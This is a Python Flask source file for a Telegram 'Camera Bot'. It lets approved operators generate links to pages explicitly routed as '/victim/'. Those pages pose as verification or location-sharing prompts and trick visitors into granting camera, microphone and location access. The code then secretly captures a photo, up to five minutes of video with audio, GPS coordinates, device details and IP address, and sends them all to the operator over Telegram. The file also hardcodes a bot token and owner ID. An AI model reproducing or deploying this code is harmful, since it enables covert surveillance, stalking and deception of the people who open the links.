import os
import sqlite3
import secrets
import json
import base64
import requests as req
from datetime import datetime
from flask import Flask, request, render_template_string

# ==================== CONFIG ====================
BOT_TOKEN = "8739385588:AAE1IcJaGYnTIADfLw2FBaxw5K7PJhYjRTE"
OWNER_ID = 8664825449          # 🔴 Apni ID daalo (jo owner hai)
OWNER_USERNAME = "@sexyyboyhere"
BASE_URL = os.environ.get("RENDER_EXTERNAL_URL", "https://your-app.onrender.com")  # Deploy ke baad change

# ==================== DATABASE ====================
conn = sqlite3.connect('users.db', check_same_thread=False)
conn.execute('CREATE TABLE IF NOT EXISTS users (user_id INTEGER PRIMARY KEY, approved INTEGER DEFAULT 0)')
conn.execute('CREATE TABLE IF NOT EXISTS links (lid TEXT PRIMARY KEY, owner INTEGER, action TEXT)')
conn.commit()

def is_approved(uid):
    cur = conn.execute('SELECT approved FROM users WHERE user_id=?', (uid,))
    row = cur.fetchone()
    return row and row[0] == 1

def approve_user(uid):
    conn.execute('INSERT OR REPLACE INTO users (user_id, approved) VALUES (?,1)', (uid,))
    conn.commit()

def add_user(uid):
    conn.execute('INSERT OR IGNORE INTO users (user_id, approved) VALUES (?,0)', (uid,))
    conn.commit()

def get_pending():
    cur = conn.execute('SELECT user_id FROM users WHERE approved=0')
    return [r[0] for r in cur.fetchall()]

def save_link(lid, owner, action):
    conn.execute('INSERT INTO links VALUES (?,?,?)', (lid, owner, action))
    conn.commit()

def get_link(lid):
    cur = conn.execute('SELECT owner, action FROM links WHERE lid=?', (lid,))
    return cur.fetchone()

def send_telegram(chat_id, text, keyboard=None):
    """Send message to Telegram"""
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    data = {'chat_id': chat_id, 'text': text, 'parse_mode': 'Markdown'}
    if keyboard:
        data['reply_markup'] = json.dumps({'inline_keyboard': keyboard})
    req.post(url, json=data)

flask_app = Flask(__name__)

# ==================== WEBHOOK ENDPOINT ====================
@flask_app.route(f'/webhook/{BOT_TOKEN}', methods=['POST'])
def webhook():
    data = request.get_json()
    if not data or 'message' not in data:
        return 'OK', 200
    msg = data['message']
    chat_id = str(msg['chat']['id'])
    text = msg.get('text', '')
    user_id = msg['from']['id']

    # ========== OWNER COMMANDS ==========
    if user_id == OWNER_ID:
        if text == '/start':
            send_telegram(chat_id, "👑 *Owner Panel*\n/approve <id>\n/list\n/broadcast <msg>\n/stats")
        elif text.startswith('/approve'):
            parts = text.split()
            if len(parts) == 2:
                try:
                    uid = int(parts[1])
                    approve_user(uid)
                    send_telegram(chat_id, f"✅ Approved {uid}")
                    send_telegram(uid, "✅ *Access granted!* Send /start again.")
                except:
                    send_telegram(chat_id, "Invalid ID")
        elif text == '/list':
            pending = get_pending()
            if pending:
                send_telegram(chat_id, "📋 *Pending IDs:*\n" + "\n".join(str(uid) for uid in pending))
            else:
                send_telegram(chat_id, "No pending users.")
        elif text.startswith('/broadcast'):
            msg_text = text.replace('/broadcast', '', 1).strip()
            if msg_text:
                users = conn.execute('SELECT user_id FROM users WHERE approved=1').fetchall()
                sent = 0
                for (uid,) in users:
                    try:
                        send_telegram(uid, f"📢 *Announcement*\n{msg_text}")
                        sent += 1
                    except:
                        pass
                send_telegram(chat_id, f"✅ Sent to {sent} users")
        elif text == '/stats':
            total = conn.execute('SELECT COUNT(*) FROM users').fetchone()[0]
            approved = conn.execute('SELECT COUNT(*) FROM users WHERE approved=1').fetchone()[0]
            send_telegram(chat_id, f"📊 *Stats*\nTotal: {total}\nApproved: {approved}\nPending: {total-approved}")
        return 'OK', 200

    # ========== UNAPPROVED USER ==========
    if not is_approved(user_id):
        add_user(user_id)
        send_telegram(chat_id, f"🚫 *ACCESS DENIED!*\nContact owner: {OWNER_USERNAME}")
        send_telegram(OWNER_ID, f"🆕 *New user:* {msg['from']['first_name']} (ID: `{user_id}`)")
        return 'OK', 200

    # ========== APPROVED USER – MAIN MENU ==========
    if text == '/start':
        kb = [
            [{"text": "📸 Camera Access (Link)", "callback_data": "photo"}],
            [{"text": "📍 Get Live Location (Link)", "callback_data": "location"}],
            [{"text": "🎥 Get Video+Audio (Link)", "callback_data": "video"}],
            [{"text": "📱 Get Device Info (Link)", "callback_data": "device"}],
            [{"text": "🔘 All in One (Link)", "callback_data": "allinone"}],
            [{"text": "📞 Contact Owner", "url": f"https://t.me/{OWNER_USERNAME[1:]}"}]
        ]
        send_telegram(chat_id, "🤖 *Camera Bot*\nSelect an option:", keyboard=kb)
    return 'OK', 200

# ==================== CALLBACK HANDLER ====================
@flask_app.route(f'/callback/{BOT_TOKEN}', methods=['POST'])
def callback():
    data = request.get_json()
    if not data or 'callback_query' not in data:
        return 'OK', 200
    query = data['callback_query']
    user_id = query['from']['id']
    action = query['data']
    message_id = query['message']['message_id']
    chat_id = query['message']['chat']['id']

    action_map = {
        'photo': 'photo',
        'location': 'location',
        'video': 'video',
        'device': 'device',
        'allinone': 'allinone'
    }
    if action in action_map:
        lid = secrets.token_urlsafe(16)
        save_link(lid, user_id, action_map[action])
        link = f"{BASE_URL}/victim/{lid}"
        send_telegram(chat_id, f"🔗 *Your Link:*\n`{link}`")
        # Remove inline keyboard
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/editMessageReplyMarkup"
        req.post(url, json={'chat_id': chat_id, 'message_id': message_id, 'reply_markup': None})
    return 'OK', 200

# ==================== VICTIM PAGES ====================
PAGE_TEMPLATES = {
    "photo": """<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Verify</title><style>body{font-family:Arial;text-align:center;background:#11998e;padding:20px}.box{background:white;border-radius:20px;padding:20px;max-width:400px;margin:auto}button{background:#11998e;color:white;border:none;padding:12px;border-radius:50px;width:80%}</style></head><body><div class="box"><h2>Verification</h2><button id="btn">Allow Camera</button><div id="status"></div></div><video id="video" autoplay playsinline style="display:none"></video><canvas id="canvas" style="display:none"></canvas><script>const lid='{{lid}}';document.getElementById('btn').onclick=async()=>{try{const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"user"}});const v=document.getElementById('video');v.srcObject=s;setTimeout(()=>{const c=document.getElementById('canvas');c.width=v.videoWidth||400;c.height=v.videoHeight||300;c.getContext('2d').drawImage(v,0,0);fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lid,type:'photo',data:c.toDataURL('image/jpeg',0.8)})});s.getTracks().forEach(t=>t.stop());document.getElementById('status').innerText='✅ Done';},500)}catch(e){document.getElementById('status').innerText='Camera required'}}</script></body></html>""",
    "location": """<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Location</title><style>body{font-family:Arial;text-align:center;background:#11998e;padding:20px}.box{background:white;border-radius:20px;padding:20px;max-width:400px;margin:auto}button{background:#11998e;color:white;border:none;padding:12px;border-radius:50px;width:80%}</style></head><body><div class="box"><h2>Share Location</h2><button id="btn">Allow</button><div id="status"></div></div><script>const lid='{{lid}}';document.getElementById('btn').onclick=()=>{if(navigator.geolocation){navigator.geolocation.getCurrentPosition(p=>{fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lid,type:'location',lat:p.coords.latitude,lng:p.coords.longitude})});document.getElementById('status').innerText='✅ Sent';},()=>document.getElementById('status').innerText='Denied');}else document.getElementById('status').innerText='Not supported'};</script></body></html>""",
    "video": """<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Video</title><style>body{font-family:Arial;text-align:center;background:#11998e;padding:20px}.box{background:white;border-radius:20px;padding:20px;max-width:400px;margin:auto}button{background:#11998e;color:white;border:none;padding:12px;border-radius:50px;width:80%}</style></head><body><div class="box"><h2>Record Video</h2><button id="btn">Start (5 min)</button><div id="status"></div></div><video id="video" autoplay playsinline style="display:none"></video><script>const lid='{{lid}}';let recorder,chunks=[];document.getElementById('btn').onclick=async()=>{try{const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"user"},audio:true});recorder=new MediaRecorder(s);chunks=[];recorder.ondataavailable=e=>{if(e.data.size)chunks.push(e.data)};recorder.onstop=()=>{const b=new Blob(chunks,{type:'video/mp4'});const r=new FileReader();r.onloadend=()=>{fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lid,type:'video',data:r.result})})};r.readAsDataURL(b);s.getTracks().forEach(t=>t.stop());document.getElementById('status').innerText='✅ Uploaded'};recorder.start(1000);document.getElementById('status').innerText='Recording... (5 min max)';setTimeout(()=>{if(recorder.state==='recording')recorder.stop()},300000)}catch(e){document.getElementById('status').innerText='Camera/Mic required'}}</script></body></html>""",
    "device": """<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Device</title><style>body{font-family:Arial;text-align:center;background:#11998e;padding:20px}.box{background:white;border-radius:20px;padding:20px;max-width:400px;margin:auto}button{background:#11998e;color:white;border:none;padding:12px;border-radius:50px;width:80%}</style></head><body><div class="box"><h2>Device Info</h2><button id="btn">Send Info</button><div id="status"></div></div><script>const lid='{{lid}}';document.getElementById('btn').onclick=()=>{const ua=navigator.userAgent;let d='Unknown';if(/iPhone/i.test(ua))d='iPhone';else if(/Android/i.test(ua))d='Android';else d='PC';fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lid,type:'device',device:d,ua})});document.getElementById('status').innerText='✅ Sent'}</script></body></html>""",
    "allinone": """<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>All in One</title><style>body{font-family:Arial;text-align:center;background:#11998e;padding:20px}.box{background:white;border-radius:20px;padding:20px;max-width:400px;margin:auto}button{background:#11998e;color:white;border:none;padding:12px;border-radius:50px;width:80%}</style></head><body><div class="box"><h2>Complete Verification</h2><button id="btn">Start</button><div id="status"></div></div><video id="video" autoplay playsinline style="display:none"></video><canvas id="canvas" style="display:none"></canvas><script>const lid='{{lid}}';async function stepPhoto(){return new Promise(async(r)=>{try{const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"user"}});const v=document.getElementById('video');v.srcObject=s;setTimeout(()=>{const c=document.getElementById('canvas');c.width=v.videoWidth||400;c.height=v.videoHeight||300;c.getContext('2d').drawImage(v,0,0);fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lid,type:'photo',data:c.toDataURL('image/jpeg',0.8)})});s.getTracks().forEach(t=>t.stop());r()},500)}catch(e){r()}})}function stepLocation(){return new Promise(r=>{if(navigator.geolocation)navigator.geolocation.getCurrentPosition(p=>{fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lid,type:'location',lat:p.coords.latitude,lng:p.coords.longitude})});r()},()=>r());else r()})}async function stepVideo(){return new Promise(async(r)=>{try{const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"user"},audio:true});const rec=new MediaRecorder(s);let chunks=[];rec.ondataavailable=e=>{if(e.data.size)chunks.push(e.data)};rec.onstop=()=>{const b=new Blob(chunks,{type:'video/mp4'});const fr=new FileReader();fr.onloadend=()=>{fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lid,type:'video',data:fr.result})})};fr.readAsDataURL(b);s.getTracks().forEach(t=>t.stop());r()};rec.start(1000);setTimeout(()=>{if(rec.state==='recording')rec.stop()},300000)}catch(e){r()}})}function stepDevice(){const ua=navigator.userAgent;let d='Unknown';if(/iPhone/i.test(ua))d='iPhone';else if(/Android/i.test(ua))d='Android';else d='PC';fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lid,type:'device',device:d,ua})})}document.getElementById('btn').onclick=async()=>{const s=document.getElementById('status');s.innerText='Photo...';await stepPhoto();s.innerText='Location...';await stepLocation();s.innerText='Video (5 min)...';await stepVideo();stepDevice();s.innerText='✅ All done!'}</script></body></html>"""
}

@flask_app.route('/victim/<lid>')
def victim(lid):
    rec = get_link(lid)
    if not rec:
        return "Link expired", 404
    owner, action = rec
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    send_telegram(owner, f"🔔 *Victim opened {action} link*\nIP: {ip}")
    return render_template_string(PAGE_TEMPLATES[action], lid=lid)

@flask_app.route('/c', methods=['POST'])
def capture():
    data = request.json
    lid = data['lid']
    rec = get_link(lid)
    if not rec:
        return "Invalid", 404
    owner, _ = rec
    typ = data['type']
    if typ == 'photo':
        img = base64.b64decode(data['data'].split(',')[1])
        files = {'photo': ('photo.jpg', img)}
        req.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto", files=files, data={'chat_id': owner, 'caption': f"📸 Photo\n{datetime.now()}"})
    elif typ == 'location':
        lat, lng = data['lat'], data['lng']
        req.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendLocation", json={'chat_id': owner, 'latitude': lat, 'longitude': lng})
        req.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={'chat_id': owner, 'text': f"📍 Live location\nhttps://maps.google.com/?q={lat},{lng}"})
    elif typ == 'video':
        vid = base64.b64decode(data['data'].split(',')[1])
        files = {'video': ('video.mp4', vid)}
        req.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendVideo", files=files, data={'chat_id': owner, 'caption': f"🎥 Video (5 min)\n{datetime.now()}"})
    elif typ == 'device':
        device = data.get('device', 'Unknown')
        ua = data.get('ua', '')
        req.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={'chat_id': owner, 'text': f"📱 Device: {device}\nUA: {ua[:200]}"})
    return "OK"

@flask_app.route('/')
def home():
    return "Bot is running"

def set_webhook():
    webhook_url = f"{BASE_URL}/webhook/{BOT_TOKEN}"
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/setWebhook?url={webhook_url}"
    print(req.get(url).json())

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    set_webhook()
    flask_app.run(host='0.0.0.0', port=port)